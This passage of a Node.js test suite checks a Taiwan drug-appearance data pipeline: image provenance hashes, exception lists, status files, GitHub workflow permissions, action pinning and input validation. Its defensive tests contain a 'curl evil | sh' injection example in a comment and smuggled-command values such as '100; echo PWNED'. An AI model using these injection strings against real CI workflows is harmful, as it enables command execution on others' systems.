      imgs: [{ file: `img/${assetKey(r['許可證字號'])}-0.webp`, src: r['外觀圖檔連結'], sha256: 'a'.repeat(64), src_bytes: 1024 }],
    })),
  };
  // 對照組：完全正確時只該有 search.js 常數與精簡 fixture 詞彙不符的錯（用完整常數比對會噪音）
  const clean = verify(payload, rows, { imgDir: null, skipContent: true })
    .filter((e) => !e.startsWith('search.js 的'));
  assert.deepEqual(clean, [], `對照組應無其他錯誤：${clean.join(' / ')}`);

  // 注入：第 0 筆的 key 正確，但下載的是第 1 筆的 src
  const bad = JSON.parse(JSON.stringify(payload));
  bad.items[0].imgs[0].src = rows[1]['外觀圖檔連結'];
  const errs = verify(bad, rows, { imgDir: null, skipContent: true }).filter((e) => !e.startsWith('search.js 的'));
  assert.equal(errs.length, 1);
  assert.match(errs[0], /imgs 來源不符/);
  // 只驗檔名的話這筆會全過——這正是 v1.1 那個過強宣稱的破口
  assert.equal(bad.items[0].imgs[0].file, `img/${assetKey(rows[0]['許可證字號'])}-0.webp`);
});

test('C12b provenance：檔案實算 sha256 與 manifest 不符時必須被抓到', () => {
  const ws = workspace();
  const rows = srcRows(1);
  const imgDir = path.join(ws.dir, 'img');
  fs.mkdirSync(imgDir);
  const content = Buffer.from('fake webp bytes');
  const real = crypto.createHash('sha256').update(content).digest('hex');
  const file = `img/${assetKey(rows[0]['許可證字號'])}-0.webp`;
  fs.writeFileSync(path.join(imgDir, path.basename(file)), content);

  const mk = (sha) => ({
    meta: { schema: 1, count: 1, source_rows: 1, vocab: { color: ['白'], shape: ['圓形'], score_mark: ['無'] } },
    items: [{ id: rows[0]['許可證字號'], imgs: [{ file, src: rows[0]['外觀圖檔連結'], sha256: sha, src_bytes: content.length }] }],
  });
  const clean = (p) => verify(p, rows, { imgDir }).filter((e) => !e.startsWith('search.js 的'));
  assert.deepEqual(clean(mk(real)), [], '實算相符時不該報錯');
  const errs = clean(mk('b'.repeat(64)));
  assert.equal(errs.length, 1);
  assert.match(errs[0], /檔案內容與 manifest 不符/);

  // 檔案不存在也要抓到
  fs.unlinkSync(path.join(imgDir, path.basename(file)));
  assert.match(clean(mk(real))[0], /檔案不存在/);
});

test('C12c verify 在缺 --source 時拒絕執行（只驗檔名等於沒驗 provenance）', () => {
  let code = 0;
  try {
    execFileSync(process.execPath, [VERIFY, '--in', path.join(ROOT, 'data/appearance.json')],
      { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] });
  } catch (e) { code = e.status; }
  assert.equal(code, 2);
});

// ── C13 例外清單 ────────────────────────────────────────────────────

test('C13 例外清單以 id+src 為鍵：精確命中才排除，同筆其餘有效圖仍保留', () => {
  const two = 'https://mcp.fda.gov.tw/a?c=o;;;https://mcp.fda.gov.tw/b?c=o';
  const rows = [srcRow({ 外觀圖檔連結: two })];
  const id = rows[0]['許可證字號'];
  const mk = (imgs) => ({
    meta: { schema: 1, count: 1, source_rows: 1, vocab: { color: ['白'], shape: ['圓形'], score_mark: ['無'] } },
    items: [{ id, imgs }],
  });
  const g = (n, src) => ({ file: `img/${assetKey(id)}-${n}.webp`, src, sha256: 'a'.repeat(64), src_bytes: 1024 });
  const clean = (p, ex) => verify(p, rows, { imgDir: null, skipContent: true, exceptions: ex })
    .filter((e) => !e.startsWith('search.js 的'));

  const ex = [{ id, src: 'https://mcp.fda.gov.tw/a?c=o', decided_at: '2026-08-12', reason: '官方連結永久回 0 bytes' }];
  // 例外命中：只排除那一張，另一張仍須保留且序號從 0 重編
  assert.deepEqual(clean(mk([g(0, 'https://mcp.fda.gov.tw/b?c=o')]), ex), []);
  // 整筆清空 → 應報錯（不得因一張壞圖遮掉同筆其餘有效圖）
  assert.match(clean(mk([]), ex)[0], /imgs 來源不符/);
  // 沒有例外時，少一張就是錯
  assert.match(clean(mk([g(0, 'https://mcp.fda.gov.tw/b?c=o')]), [])[0], /imgs 來源不符/);
});

test('C13b 例外的 id 或 src 對不上來源 → 報陳舊例外；缺欄位 → 報缺欄位', () => {
  const rows = [srcRow()];
  const id = rows[0]['許可證字號'];
  const payload = {
    meta: { schema: 1, count: 1, source_rows: 1, vocab: { color: ['白'], shape: ['圓形'], score_mark: ['無'] } },
    items: [{ id, imgs: [{ file: `img/${assetKey(id)}-0.webp`, src: rows[0]['外觀圖檔連結'], sha256: 'a'.repeat(64), src_bytes: 1024 }] }],
  };
  const clean = (ex) => verify(payload, rows, { imgDir: null, skipContent: true, exceptions: ex })
    .filter((e) => !e.startsWith('search.js 的'));

  assert.match(clean([{ id: '不存在的字號', src: 'x', decided_at: '2026-08-12', reason: 'r' }])[0], /陳舊例外/);
  assert.match(clean([{ id, src: 'https://不在來源', decided_at: '2026-08-12', reason: 'r' }])[0], /陳舊例外/);
  assert.ok(clean([{ id, src: rows[0]['外觀圖檔連結'], decided_at: '', reason: '' }])
    .some((e) => /缺欄位/.test(e)));
});

// ── verify 的其他不變量 ─────────────────────────────────────────────

test('C-extra verify 抓得到 count 不符、id 重複、缺 id、來源與產物集合不一致', () => {
  const rows = srcRows(2);
  const base = () => ({
    meta: { schema: 1, count: 2, source_rows: 2, vocab: { color: ['白'], shape: ['圓形'], score_mark: ['無'] } },
    items: rows.map((r) => ({
      id: r['許可證字號'],
      imgs: [{ file: `img/${assetKey(r['許可證字號'])}-0.webp`, src: r['外觀圖檔連結'], sha256: 'a'.repeat(64), src_bytes: 1024 }],
    })),
  });
  const clean = (p) => verify(p, rows, { imgDir: null, skipContent: true }).filter((e) => !e.startsWith('search.js 的'));
  assert.deepEqual(clean(base()), []);

  const badCount = base(); badCount.meta.count = 3;
  assert.match(clean(badCount)[0], /meta\.count 3 與實際筆數 2 不符/);

  const dupId = base(); dupId.items[1].id = dupId.items[0].id;
  assert.ok(clean(dupId).some((e) => /id 重複/.test(e)));

  const noId = base(); delete noId.items[0].id;
  assert.ok(clean(noId).some((e) => /缺 id/.test(e)));

  const badSchema = base(); badSchema.meta.schema = 2;
  assert.match(clean(badSchema)[0], /meta\.schema 應為 1/);
});

// ── ZIP 讀取器本身 ──────────────────────────────────────────────────

test('C-zip 讀取器：store 與 deflate 都能讀，截斷的 ZIP 會被擋下', () => {
  const rows = srcRows(2);
  for (const deflate of [false, true]) {
    const buf = makeZip([{ name: '42_5.json', content: JSON.stringify(rows) }], { deflate });
    const picked = pickDataFile(readZipEntries(buf));
    assert.equal(picked.rows.length, 2, `deflate=${deflate}`);
    assert.equal(picked.mtime, '2026-08-10');
  }
  const truncated = makeZip([{ name: '42_5.json', content: JSON.stringify(rows) }]).subarray(0, 40);
  assert.throws(() => readZipEntries(truncated), /End of Central Directory/);
});

// ── C14 狀態檔（D28）／C18–C19 workflow 契約 ──────────────────────

/**
 * 逐一讀出 `.github/workflows/` 底下的 workflow，**先剝掉 YAML 註解**。
 *
 * 剝註解是必要的：解釋規則的註解本身會含有被搜尋的字串
 * （C18 的 `issues: write` 就是），掃全檔的話把真正的設定拿掉也會通過
 * ——變異 F12 實跑存活過一次。同 `ui-smoke` 的 `stripComments` 理由。
 */
function workflows() {
  const dir = path.join(ROOT, '.github/workflows');
  return fs.readdirSync(dir).filter((f) => /\.ya?ml$/.test(f)).map((file) => {
    const lines = fs.readFileSync(path.join(dir, file), 'utf8')
      .split('\n').map((l) => l.replace(/(^|\s)#.*$/, ''));
    const start = lines.findIndex((l) => /^permissions:/.test(l));
    const block = [];
    if (start >= 0) {
      for (let i = start + 1; i < lines.length && /^\s+\S/.test(lines[i]); i++) block.push(lines[i].trim());
    }
    return { file, lines, block };
  });
}

test('C14 buildStatus：欄位齊全、來源缺 mtime 時寧可缺欄位也不拿檢查日頂替', () => {
  const now = new Date('2026-08-09T20:17:00Z');   // 台北 2026-08-10 04:17（排程時刻）

  const full = buildStatus(
    { schema: 1, count: 6295, source_version: '2026-08-10' }, now);
  assert.deepEqual(full, {
    schema: 1, last_checked: '2026-08-10', source_version: '2026-08-10', count: 6295,
  });

  // 來源沒給 mtime 時：欄位整個不存在，**不得**用 last_checked 填。
  // 那會把「我方檢查日」講成「TFDA 資料日」，是頁尾上最誤導的一種錯。
  const noVer = buildStatus({ schema: 1, count: 6295 }, now);
  assert.equal('source_version' in noVer, false);
  assert.deepEqual(noVer, { schema: 1, last_checked: '2026-08-10', count: 6295 });

  // 對照組：不同時刻確實會算出不同的 last_checked（證明不是寫死）
  assert.equal(
    buildStatus({ schema: 1, count: 1 }, new Date('2026-08-12T16:00:00Z')).last_checked,
    '2026-08-13');
});

test('C14b buildStatus 對壞掉的 meta 一律中止，不產生看起來正常的狀態檔', () => {
  for (const bad of [
    null, undefined, 'meta',
    { count: 6295 },                          // 缺 schema
    { schema: 2, count: 6295 },               // schema 不是 1
    { schema: 1 },                            // 缺 count
    { schema: 1, count: 0 },                  // 0 筆不是合法的已發布狀態
    { schema: 1, count: -1 },
    { schema: 1, count: 6295.5 },
    { schema: 1, count: '6295' },             // 字串會讓前端的 toLocaleString 靜默失效
  ]) {
    assert.throws(() => buildStatus(bad), /appearance\.json|meta\./,
      `C14b: ${JSON.stringify(bad)} 未中止`);
  }
});

test('C14c 已發布的 status.json 與 appearance.json 一致（漂移即紅燈）', () => {
  const statusPath = path.join(ROOT, 'data/status.json');
  const dataPath = path.join(ROOT, 'data/appearance.json');
  if (!fs.existsSync(statusPath) || !fs.existsSync(dataPath)) return;   // 首建前允許不存在

  const status = JSON.parse(fs.readFileSync(statusPath, 'utf8'));
  const meta = JSON.parse(fs.readFileSync(dataPath, 'utf8')).meta;
  assert.equal(status.schema, 1);
  assert.match(status.last_checked, /^\d{4}-\d{2}-\d{2}$/, 'C14c: last_checked 不是 YYYY-MM-DD');
  assert.equal(status.count, meta.count, 'C14c: 筆數與 appearance.json 不一致');
  assert.equal(status.source_version, meta.source_version,
    'C14c: 來源版本與 appearance.json 不一致');
  // 檢查日不得早於來源資料日——那代表狀態檔是舊的，或有人手改過
  assert.ok(status.last_checked >= meta.source_version,
    'C14c: last_checked 早於 source_version');
});

test('C18 workflow 宣告的 permissions 必須涵蓋它實際用到的 API', () => {
  // 這條守的是一個**曾經一直是斷的**安全網：`permissions:` 一旦指定，
  // 未列出的權限全部變成 none，於是「失敗時開 issue」會靜靜地 403，
  // 週更失敗就只紅在 Actions 頁裡沒人看到。
  //
  // **必須先剝掉 YAML 註解再掃。** 解釋這條規則的註解本身含有 `issues: write`，
  // 掃全檔的話拿掉真正的權限也會通過（實跑變異 F12 存活過）。
  // 掃**全部** workflow，不是只有 update-data.yml：同一個坑在姊妹檔一樣會發生，
  // 而「只檢查出過事的那一支」等於等下一支自己出事。
  let sawIssues = 0;
  let sawPush = 0;
  for (const { file, lines, block } of workflows()) {
    const body = lines.join('\n');
    // 「用到什麼 API」→「需要什麼權限」。要加新的 API 就在這裡登記。
    const NEEDS = [
      [/issues\.create|issues\.createComment/, 'issues: write'],
      [/git push/, 'contents: write'],
    ];
    for (const [api, perm] of NEEDS) {
      if (!api.test(body)) continue;
      assert.ok(block.length > 0, `C18: ${file} 用到 ${api} 卻沒有 permissions 區塊`);
      assert.ok(block.includes(perm),
        `C18: ${file} 用到 ${api} 但 permissions 沒有 ${perm}（未列出的權限一律為 none）`);
    }
    if (/issues\.create/.test(body)) sawIssues++;
    if (/git push/.test(body)) sawPush++;
  }
  // 對照組：真的有 workflow 用到這兩者，否則整條靠「都沒用到」通過
  assert.ok(sawIssues >= 2, `C18: 對照組失效 —— 只有 ${sawIssues} 支 workflow 用到 issues.create`);
  assert.ok(sawPush >= 1, 'C18: 對照組失效 —— 沒有 workflow 用到 git push');
});

test('C19 workflow 的 action 一律 pin 到完整 commit SHA，不得用可移動的 tag', () => {
  // tag 是可移動的：上游被接管或誤推，`@v7` 下一次跑就換成別的程式碼，
  // 而這個 workflow 有 contents: write 與 issues: write。
  // repo 其餘三個 action 一直都是 pin 的，`actions/github-script` 是唯一漏網的。
  const offenders = [];
  let total = 0;
  for (const { file, lines } of workflows()) {
    lines.forEach((l, i) => {
      const m = l.match(/^\s*(?:-\s*)?uses:\s*(\S+)/);
      if (!m) return;
      total++;
      const ref = m[1].split('@')[1];
      if (!/^[0-9a-f]{40}$/.test(ref ?? '')) offenders.push(`${file}:${i + 1} → ${m[1]}`);
    });
  }
  assert.ok(total >= 8, `C19: 只掃到 ${total} 個 uses —— 掃描已失效，不是「沒有 action」`);
  assert.deepEqual(offenders, [], `C19: 未 pin SHA 的 action：\n  ${offenders.join('\n  ')}`);
});

test('C32 setup-uv 的 cache-dependency-glob 指向實際存在的 PEP 723 相依宣告', () => {
  // 相依寫在 fetch-images.py／fetch_images_probe.py 的 `# /// script` 檔頭，repo 沒有 requirements 或 uv.lock。
  // 不指定 glob 時 setup-uv 的預設樣式什麼都比對不到 → 每次 run 一則 annotation 警告、快取永不失效。
  // 檔案改名或搬走時，glob 會靜靜地退回「比對不到」，所以這裡驗的是**檔案存在且真的是相依來源**。
  let total = 0;
  const problems = [];
  for (const { file, lines } of workflows()) {
    lines.forEach((l, i) => {
      if (!/^\s*-?\s*uses:\s*astral-sh\/setup-uv@/.test(l)) return;
      total++;
      const item = l.search(/\S/);
      const body = [];
      for (let j = i + 1; j < lines.length; j++) {
        const t = lines[j];
        if (t.trim() === '') continue;
        if (t.search(/\S/) <= item) break;   // 下一個步驟或區塊
        body.push(t);
      }
      const k = body.findIndex((t) => /^\s*cache-dependency-glob:\s*\|\s*$/.test(t));
      if (k < 0) { problems.push(`${file}:${i + 1} 缺 cache-dependency-glob`); return; }
      const ind = body[k].search(/\S/);
      const globs = [];
      for (let j = k + 1; j < body.length && body[j].search(/\S/) > ind; j++) globs.push(body[j].trim());
      if (globs.length === 0) problems.push(`${file}:${i + 1} cache-dependency-glob 是空的`);
      for (const g of globs) {
        const fp = path.join(ROOT, g);
        if (!fs.existsSync(fp)) { problems.push(`${file}:${i + 1} ${g} 不存在`); continue; }
        if (!/^# \/\/\/ script$/m.test(fs.readFileSync(fp, 'utf8'))) problems.push(`${file}:${i + 1} ${g} 沒有 PEP 723 檔頭`);
      }
    });
  }
  assert.ok(total >= 4, `C32: 只掃到 ${total} 個 setup-uv —— 掃描已失效`);
  assert.deepEqual(problems, [], `C32:\n  ${problems.join('\n  ')}`);
});

// ── C20 oracle 獨立性（D13 ＋ plan-imprint-variant.md C20）───────────
//
// **在此之前，「oracle 不 import search.js」只寫在註解裡，沒有任何測試在守。**
// 一次「順手 import 一下 flip()」的編輯就會讓雙實作靜默塌縮成單實作，
// 而所有測試照樣全綠——因為兩邊會同時錯。

/**
 * 剝掉 JS 註解，避免註解裡出現的 import 語句被當成真的依賴。
 *
 * 與 C18 剝 YAML 註解是同一條教訓：**解釋規則的註解本身含有規則要找的字串**——
 * `make-expected.mjs` 的檔頭就寫著「刻意不 import search.js」。
 */
function stripJsComments(src) {
  let out = '';
  let i = 0;
  while (i < src.length) {
    const two = src.slice(i, i + 2);
    if (two === '//') { while (i < src.length && src[i] !== '\n') i++; out += '\n'; continue; }
    if (two === '/*') {
      i += 2;
      while (i < src.length && src.slice(i, i + 2) !== '*/') i++;
      i += 2; out += ' '; continue;
    }
    const ch = src[i];
    if (ch === '"' || ch === "'" || ch === '`') {
      let j = i + 1;
      while (j < src.length && src[j] !== ch) { if (src[j] === '\\') j++; j++; }
      out += src.slice(i, j + 1);
      i = j + 1; continue;
    }
    out += ch; i++;
  }
  return out;
}

/** 一個模組的所有**相對路徑**依賴：static import／export from／dynamic import／require。 */
function localDeps(file) {
  const src = stripJsComments(fs.readFileSync(file, 'utf8'));
  const specs = [];
  const patterns = [
    /\b(?:import|export)\b[^;]*?\bfrom\s*(['"`])([^'"`]+)\1/g,
    /\bimport\s*\(\s*(['"`])([^'"`]+)\1\s*\)/g,
    /\brequire\s*\(\s*(['"`])([^'"`]+)\1\s*\)/g,
    /\bimport\s*(['"`])([^'"`]+)\1\s*;/g,
  ];
  for (const re of patterns) for (const m of src.matchAll(re)) specs.push(m[2]);
  return [...new Set(specs)]
    .filter((s) => s.startsWith('.'))
    .map((s) => path.resolve(path.dirname(file), s));
}

const resolveModule = (p) =>
  [p, `${p}.js`, `${p}.mjs`, path.join(p, 'index.js'), path.join(p, 'index.mjs')]
    .find((c) => fs.existsSync(c) && fs.statSync(c).isFile());

test('C20 oracle 不得依賴 production 搜尋語意 —— 遞迴掃整個 dependency closure', () => {
  const FORBIDDEN = new Set([path.resolve(path.join(ROOT, 'search.js'))]);
  const ORACLES = [
    path.join(ROOT, 'tools/make-expected.mjs'),
    path.join(ROOT, 'tools/make-fixtures.mjs'),
  ].filter((p) => fs.existsSync(p));

  assert.ok(ORACLES.length >= 1, 'C20: 一個 oracle 都沒掃到 —— 掃描已失效');

  for (const oracle of ORACLES) {
    const seen = new Set([path.resolve(oracle)]);
    const queue = [path.resolve(oracle)];
    const via = new Map([[path.resolve(oracle), [path.basename(oracle)]]]);

    while (queue.length) {
      const cur = queue.shift();
      for (const dep of localDeps(cur)) {
        const resolved = resolveModule(dep);
        if (!resolved) continue;
        const abs = path.resolve(resolved);
        if (seen.has(abs)) continue;
        seen.add(abs);
        via.set(abs, [...(via.get(cur) ?? []), path.relative(ROOT, abs)]);

        assert.ok(
          !FORBIDDEN.has(abs),
          `C20: ${path.basename(oracle)} 經由 ${via.get(abs).join(' → ')} 依賴了 production 搜尋語意。\n`
          + '  oracle 只要間接 import 到 search.js，兩邊就會同時錯、同時綠。\n'
          + '  「只禁檔名」擋不住把共用語意搬到第三個模組（變異 F13-14）。',
        );
        queue.push(abs);
      }
    }
  }
});

test('C20b 掃描器本身有效 —— 對照組（沒有這條，C20 可能是空的）', () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'c20-'));
  const decoy = path.join(tmp, 'decoy.mjs');
  const shared = path.join(tmp, 'shared.mjs');

  fs.writeFileSync(shared, "export { flip } from '../search.js';\n");
  fs.writeFileSync(decoy, "import { flip } from './shared.mjs';\n");
  assert.deepEqual(
    localDeps(decoy).map((p) => path.basename(p)), ['shared.mjs'],
    'C20b: 掃不到相對 import —— C20 是空的',
  );
  assert.deepEqual(
    localDeps(shared).map((p) => path.basename(p)), ['search.js'],
    'C20b: 掃不到 re-export —— 把語意搬到第三個模組就能繞過 C20',
  );

  fs.writeFileSync(decoy, "const m = await import('./shared.mjs');\n");
  assert.deepEqual(
    localDeps(decoy).map((p) => path.basename(p)), ['shared.mjs'],
    'C20b: 掃不到 dynamic import',
  );

  fs.writeFileSync(decoy, "// import { flip } from './shared.mjs';\nexport const x = 1;\n");
  assert.deepEqual(localDeps(decoy), [], 'C20b: 註解裡的 import 被誤判為真的依賴');

  fs.rmSync(tmp, { recursive: true, force: true });
});

// ── C25／C26 workflow 輸入與原始碼衛生（2026-10 覆審 Low）─────────────

/**
 * 取出某支 workflow 裡**名稱含 `stepName`** 的 step 的 `run:` 與 `env:`（已剝註解）。
 * 只認本 repo 用到的兩種寫法：`run: |`／`run: >` 區塊，與單行 `run: <cmd>`。
 */
function stepOf(file, stepName) {
  const { lines } = workflows().find((w) => w.file === file);
  const at = lines.findIndex((l) => /^\s*- name:/.test(l) && l.includes(stepName));
  assert.ok(at >= 0, `${file} 找不到 step「${stepName}」`);
  const indent = lines[at].indexOf('-') + 2;
  const body = [];
  for (let i = at + 1; i < lines.length; i++) {
    const l = lines[i];
    if (l.trim() === '') { body.push(''); continue; }
    if (l.search(/\S/) < indent) break;
    body.push(l);
  }
  const keyBlock = (key) => {
    const k = body.findIndex((l) => new RegExp(`^\\s*${key}:`).test(l));
    if (k < 0) return null;
    const own = body[k].search(/\S/);
    const inline = body[k].replace(new RegExp(`^\\s*${key}:\\s*`), '');
    const rest = [];
    for (let i = k + 1; i < body.length && (body[i] === '' || body[i].search(/\S/) > own); i++) rest.push(body[i]);
    const minIndent = Math.min(...rest.filter(Boolean).map((l) => l.search(/\S/)));
    return { inline, block: rest.map((l) => l.slice(Number.isFinite(minIndent) ? minIndent : 0)) };
  };
  return { run: keyBlock('run'), env: keyBlock('env') };
}

/** 以 bash 實跑某 step 的 run 腳本；`stubs` 是在腳本前宣告的 shell 函式（攔截 node／uv）。 */
function runStep(step, env, stubs) {
  const script = step.run.inline.startsWith('>')
    ? step.run.block.join(' ')                        // folded：換行折成空白
    : step.run.block.join('\n');
  try {
    const out = execFileSync('bash', ['-c', `set -euo pipefail\n${stubs}\n${script}`],
      { encoding: 'utf8', env: { PATH: process.env.PATH, ...env }, stdio: ['ignore', 'pipe', 'pipe'] });
    return { code: 0, out };
  } catch (e) {
    return { code: e.status ?? -1, out: `${e.stdout ?? ''}${e.stderr ?? ''}` };
  }
}

test('C25 workflow 的 run 腳本不得直接內插 ${{ }} —— 輸入一律走 env（防 script injection）', () => {
  // `${{ github.event.inputs.x }}` 在 run 裡是**字串替換後才交給 shell**，
  // 輸入 `100; curl evil | sh` 就是一行指令。走 env 的話它只是一個變數值。
  let runBlocks = 0;
  for (const { file, lines } of workflows()) {
    for (let i = 0; i < lines.length; i++) {
      const m = lines[i].match(/^(\s*)(- )?run:/);
      if (!m) continue;
      runBlocks++;
      const own = lines[i].search(/run:/);
      const chunk = [lines[i]];
      for (let j = i + 1; j < lines.length && (lines[j].trim() === '' || lines[j].search(/\S/) > own); j++) chunk.push(lines[j]);
      assert.doesNotMatch(chunk.join('\n'), /\$\{\{/, `C25: ${file} 第 ${i + 1} 行的 run 腳本直接內插了 \${{ }}`);
    }
  }
  assert.ok(runBlocks >= 10, `C25: 對照組失效 —— 只掃到 ${runBlocks} 個 run 區塊`);
});

test('C25b verify-images 的 sample 走 env 且實跑驗證為正整數（非法值不得進到 fetch-images）', () => {
  const step = stepOf('verify-images.yml', '新鮮度檢查');
  assert.ok(step.env && step.env.block.some((l) => /^SAMPLE:\s*\$\{\{.*inputs\.sample/.test(l)),
    'C25b: sample 沒有經由 env.SAMPLE 傳入');
  const stubs = 'uv() { echo "UV $*"; }';
  for (const ok of ['100', '5', '1000']) {
    const r = runStep(step, { SAMPLE: ok }, stubs);
    assert.equal(r.code, 0, `C25b: SAMPLE=${ok} 應通過：${r.out}`);
    assert.match(r.out, new RegExp(`UV run tools/fetch-images\\.py .*--sample ${ok}\\b`));
  }
  for (const bad of ['', '0', '-1', '1.5', 'abc', '100; echo PWNED', '$(echo 9)', '99999']) {
    const r = runStep(step, { SAMPLE: bad }, stubs);
    assert.notEqual(r.code, 0, `C25b: SAMPLE=${JSON.stringify(bad)} 被放行`);
    assert.doesNotMatch(r.out, /UV run/, `C25b: SAMPLE=${JSON.stringify(bad)} 仍呼叫了 fetch-images`);
    // 錯誤訊息會回顯輸入，所以只認「自成一行」的 PWNED——那才代表注入的指令真的執行了
    assert.doesNotMatch(r.out, /^PWNED$/m, `C25b: SAMPLE=${JSON.stringify(bad)} 的注入被執行`);
  }
});

test('C25c update-data 的 allow_any_delta 為 boolean 輸入，只有 true 才加 --allow-any-delta', () => {
  // 用剝過註解、去掉空行的版本：解釋這個輸入的註解夾在 inputs: 與鍵之間
  const wf = workflows().find((w) => w.file === 'update-data.yml').lines.filter((l) => l.trim()).join('\n');
  assert.match(wf, /workflow_dispatch:\s*\n\s+inputs:\s*\n\s+allow_any_delta:[\s\S]*?type:\s*boolean[\s\S]*?default:\s*false/,
    'C25c: 缺 boolean 的 allow_any_delta 輸入（預設必須 false）');
  const step = stepOf('update-data.yml', '建置 canonical');
  assert.ok(step.env && step.env.block.some((l) => /^ALLOW_ANY_DELTA:\s*\$\{\{.*inputs\.allow_any_delta/.test(l)),
    'C25c: allow_any_delta 沒有經由 env 傳入');
  const stubs = 'node() { echo "NODE $*"; }';
  const yes = runStep(step, { ALLOW_ANY_DELTA: 'true' }, stubs);
  assert.equal(yes.code, 0, yes.out);
  assert.match(yes.out, /NODE tools\/fetch-appearance\.mjs --allow-any-delta/);
  // 排程觸發時 inputs 不存在 → 空字串；以及任何非 'true' 的值，都不得放行
  for (const v of ['', 'false', 'TRUE', '1', 'true; echo x']) {
    const r = runStep(step, { ALLOW_ANY_DELTA: v }, stubs);
    assert.equal(r.code, 0, r.out);
    assert.match(r.out, /NODE tools\/fetch-appearance\.mjs/, 'C25c: 對照組——建置本身必須照跑');
    assert.doesNotMatch(r.out, /--allow-any-delta/, `C25c: ALLOW_ANY_DELTA=${JSON.stringify(v)} 被當成放行`);
  }
});

test('C26 原始碼不得含字面 NUL 字元（工具會把檔案當 binary，grep／diff／review 全部失明）', () => {
  // verify-data.mjs 曾以字面 U+0000 當 Map 鍵分隔符：`git diff` 顯示 Binary files differ、
  // `grep` 回「binary file matches」，那一行在 review 時等於隱形。
  const exts = /\.(m?js|py|ya?ml|json|md|html)$/;
  const dirs = ['.', 'tools', 'tests', '.github/workflows', '.ai-review'];
  let scanned = 0;
  for (const d of dirs) {
    for (const f of fs.readdirSync(path.join(ROOT, d))) {
      const p = path.join(ROOT, d, f);
      if (!exts.test(f) || !fs.statSync(p).isFile()) continue;
      if (/baseline-|expected-/.test(f)) continue;           // 凍結資料檔，不是原始碼
      scanned++;
      assert.equal(fs.readFileSync(p).indexOf(0), -1, `C26: ${path.relative(ROOT, p)} 含字面 NUL`);
    }
  }
  assert.ok(scanned >= 20, `C26: 對照組失效 —— 只掃了 ${scanned} 個檔`);
});

// ── D41 大圖延後（v1.14）：--publish 與 verify 的狀態契約 ─────────────

/** 建好 staging，把前 n 張設為延後、其餘設為完整鏡像 */
function stagedWithDeferred(n, total = 5100) {
  const ws = workspace();
  const zip = writeZip(ws.dir, srcRows(total));
  assert.equal(run(['--source', zip, '--out', ws.out, '--vocab-lock', ws.lock]).code, 0);
  const stagedPath = `${ws.out}.staging`;
  const staged = JSON.parse(fs.readFileSync(stagedPath, 'utf8'));
  staged.items.flatMap((it) => it.imgs).forEach((g, i) => {
    if (i < n) { g.sha256 = null; g.src_bytes = null; g.deferred = true; }
    else { g.sha256 = 'a'.repeat(64); g.src_bytes = 1234; }
  });
  staged.meta.images_bytes = 91239644;
  fs.writeFileSync(stagedPath, JSON.stringify(staged), 'utf8');
  return { ws, stagedPath };
}

test('C28a --publish：整份 20 張延後＋其餘完整鏡像 → 成功，逐圖符合階段 C（完整發布成功對照）', () => {
  const { ws } = stagedWithDeferred(DEFER_MAX);
  const r = run(['--out', ws.out, '--publish']);
  assert.equal(r.code, 0, r.stderr);
  const imgs = JSON.parse(fs.readFileSync(ws.out, 'utf8')).items.flatMap((it) => it.imgs);
  assert.equal(imgs.length, 5100, 'C28a: 發布後圖項數量被改動');
  assert.equal(imgs.filter((g) => g.deferred === true).length, DEFER_MAX);
  assert.ok(imgs.every((g) => imgStateError(g) === null), 'C28a: 發布產物有不合法的逐圖狀態');
});

test('C28d --publish：手改 staging 塞入 21 張延後、其餘守門皆合法 → 拒絕且指明超限，不消耗 staging', () => {
  const { ws, stagedPath } = stagedWithDeferred(DEFER_MAX + 1);
  const before = fs.readFileSync(stagedPath);
  const r = run(['--out', ws.out, '--publish']);
  assert.notEqual(r.code, 0);
  assert.match(r.stderr, new RegExp(`延後 ${DEFER_MAX + 1} 張，超過上限 ${DEFER_MAX}`), 'C28d: 拒絕原因不是超限');
  assert.ok(!fs.existsSync(ws.out), 'C28d: 拒絕切換時不得產生正式版');
  assert.ok(before.equals(fs.readFileSync(stagedPath)), 'C28d: 拒絕切換不得改動候選版本');
});

test('C28d-2 --publish：已有正式版時，超限拒絕不得改動正式版位元組', () => {
  const ws = workspace();
  publish(ws, srcRows(5100));
  const published = fs.readFileSync(ws.out);
  const stagedPath = `${ws.out}.staging`;
  const staged = JSON.parse(published.toString('utf8'));
  staged.items.flatMap((it) => it.imgs).slice(0, DEFER_MAX + 1)
    .forEach((g) => { g.sha256 = null; g.src_bytes = null; g.deferred = true; });
  fs.writeFileSync(stagedPath, JSON.stringify(staged), 'utf8');
  const r = run(['--out', ws.out, '--publish']);
  assert.notEqual(r.code, 0);
  assert.ok(published.equals(fs.readFileSync(ws.out)), 'C28d: 正式版被改動');
  assert.ok(fs.existsSync(stagedPath), 'C28d: staging 被消耗');
});

test('C29b --publish：非法逐圖狀態各自被拒（deferred:false、deferred 配 sha256、延後圖 src_bytes 非 null、無 deferred 卻 null）', () => {
  const mutations = [
    ['deferred:false', (g) => { g.deferred = false; }],
    ['deferred 配合法 sha256', (g) => { g.deferred = true; g.sha256 = 'a'.repeat(64); g.src_bytes = null; }],
    ['延後圖 src_bytes 非 null', (g) => { g.deferred = true; g.sha256 = null; g.src_bytes = 1234; }],
    ['無 deferred 卻 sha256 null', (g) => { delete g.deferred; g.sha256 = null; g.src_bytes = null; }],
  ];
  for (const [label, mut] of mutations) {
    const { ws, stagedPath } = stagedWithDeferred(1);
    const staged = JSON.parse(fs.readFileSync(stagedPath, 'utf8'));
    mut(staged.items[0].imgs[0]);
    fs.writeFileSync(stagedPath, JSON.stringify(staged), 'utf8');
    const r = run(['--out', ws.out, '--publish']);
    assert.notEqual(r.code, 0, `C29b: ${label} 被放行`);
    assert.ok(!fs.existsSync(ws.out), `C29b: ${label} 產生了正式版`);
  }
});

test('C29a／b／c verify：合法延後圖照過；同一案例只改一處各自被拒；非延後圖的缺檔與 hash 不符照抓', () => {
  const ws = workspace();
  const two = 'https://mcp.fda.gov.tw/a?c=o;;;https://mcp.fda.gov.tw/b?c=o';
  const rows = [srcRow({ 外觀圖檔連結: two }), ...srcRows(2).slice(1)];
  const id = rows[0]['許可證字號'];
  const id2 = rows[1]['許可證字號'];
  const imgDir = path.join(ws.dir, 'img');
  fs.mkdirSync(imgDir);
  const content = Buffer.from('mirrored webp');
  const sha = crypto.createHash('sha256').update(content).digest('hex');
  const file0 = `img/${assetKey(id)}-0.webp`;
  const file1 = `img/${assetKey(id)}-1.webp`;
  const file2 = `img/${assetKey(id2)}-0.webp`;
